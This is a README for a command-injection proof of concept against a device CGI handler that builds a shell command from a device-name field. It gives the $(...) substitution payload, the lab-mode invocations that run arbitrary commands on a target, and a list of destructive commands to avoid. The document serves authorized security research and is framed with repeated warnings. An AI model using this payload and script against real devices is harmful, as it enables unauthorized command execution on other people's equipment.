# Command-injection demonstration PoC

> **DEMONSTRATION ONLY.** Use this only on devices, networks, and accounts you
> own or have explicit written permission to test. Do not use it against
> production systems or third parties. Do not use destructive commands,
> reverse shells, persistence, or data exfiltration.

The local demo is allowlisted and safe. Lab mode accepts arbitrary commands so
an authorized researcher can collect a clear proof, but it is meant to show
*why* the string construction matters — not to provide a stealthy or
destructive remote shell.

## What the PoC shows

The vulnerable handler builds a shell command from a form field:

```text
lan add_reservRecord <ip> <mac> "<deviceName>" 1
```

If `deviceName` contains `$(...)`, the shell can evaluate it even though the
field is inside double quotes. The PoC sends a substitution such as:

```text
x$(id -u)
```

Nothing is returned by the real CGI because the command output is not part of
the HTTP response. The script therefore uses two proof styles:

* **Local demo:** a mock CGI prints the injected command’s output.
* **Lab mode:** `sleep` proves execution by response timing, while `id`,
  `hostname`, and `uname` write to `/tmp/p` on the device for inspection
  through an authorized console.

## Local demo

No device or network target is used.

```bash
python3 scripts/poc_cmd_injection.py --mode demo
```

Expected shape:

```text
Payload sent to local mock: x$(id -u)
Mock response:
{
  "result": true,
  "stdout": "mock reservation name: x1000\n",
  "stderr": ""
}
```

The `stdout` value shows the command substitution being evaluated before the
mock reservation name is printed.

## Authorized lab mode

Prerequisites:

* a lab device you own or are explicitly authorized to test;
* a valid lab login;
* a recovery path;
* confirmation that the target build actually contains the handler.

Example:

```bash
python3 scripts/poc_cmd_injection.py --mode lab \
  --base-url https://<lab-device> \
  --username <lab-user> \
  --insecure \
  --i-have-authorization \
  --command sleep --sleep-seconds 5
```

`--insecure` skips TLS certificate verification for a lab self-signed
certificate. Omit it if the lab device has a trusted certificate.

The script will prompt for the password if `--password` is omitted. Do not put
a password in shell history or in a screenshot.

### Running commands

Lab mode accepts any command. By default, stdout and stderr are redirected to
`/tmp/p` on the device because the real CGI does not return command output.

```bash
# Show the numeric UID
--command "id"

# Read a version/config file
--command "cat /etc/version"

# List a directory
--command "ls -la /tmp"

# Prove execution by timing, with no output file
--command "sleep 5" --no-capture
```

Use `--output-file /tmp/myproof` to choose a different output file, or
`--no-capture` when the command manages its own output or should run
asynchronously. The output file must be a simple path under `/tmp/`.

Read the file through a serial console or another authorized access method:

```bash
cat /tmp/p
```

Then remove it:

```bash
rm -f /tmp/p
```

Only run benign proof commands. Do not run `reboot`, `rm`, `mkfs`, reverse
shells, persistence commands, or anything that changes device state.

### Timing mode

```bash
python3 scripts/poc_cmd_injection.py --mode lab \
  --base-url https://<lab-device> \
  --username <lab-user> \
  --insecure \
  --i-have-authorization \
  --command sleep --sleep-seconds 5
```

If the response is delayed by roughly the requested sleep time, the injected
command ran. If it returns immediately, the endpoint may be patched, stubbed,
or rejecting the request.

### File-marker mode

```bash
python3 scripts/poc_cmd_injection.py --mode lab \
  --base-url https://<lab-device> \
  --username <lab-user> \
  --insecure \
  --i-have-authorization \
  --command id
```

The HTTP response will not contain the UID. Check `/tmp/p` on the device.

## What the script does and does not do

* It does not include default credentials.
* It does not include a reverse shell, persistence, or exfiltration.
* It does **not** bypass authentication or anti-CSRF controls.
* It does **not** target a device without `--i-have-authorization`.
* Lab mode supports arbitrary commands, but you are responsible for choosing
  safe, authorized proof commands. The warning is not decorative.

The local demo remains allowlisted and never contacts a device. Use lab mode
only on a device you own or are explicitly authorized to test.

## Common problems

| Problem | Check |
|---|---|
| Login rejected | Correct lab username/password; account not locked. |
| No login token | Endpoint path or build may differ; verify the CGI paths in the lab. |
| Endpoint returns success but no timing/file | Handler may be stubbed or patched, or the injection field may be filtered. |
| TLS error | Use `--insecure` only for the lab device, or install its CA. |
| 404 | The target build may not expose the LAN-static Add path. |

## Cleanup

Remove the test reservation through the device UI or an authorized management
path, and remove `/tmp/p` after collecting the proof.

## Legal

This PoC is for authorized security research and education. You are
responsible for complying with the law, the device owner’s rules, and the
vendor’s disclosure policy. See [`../SECURITY.md`](../SECURITY.md) and the
legal disclaimer in the [README](../README.md).
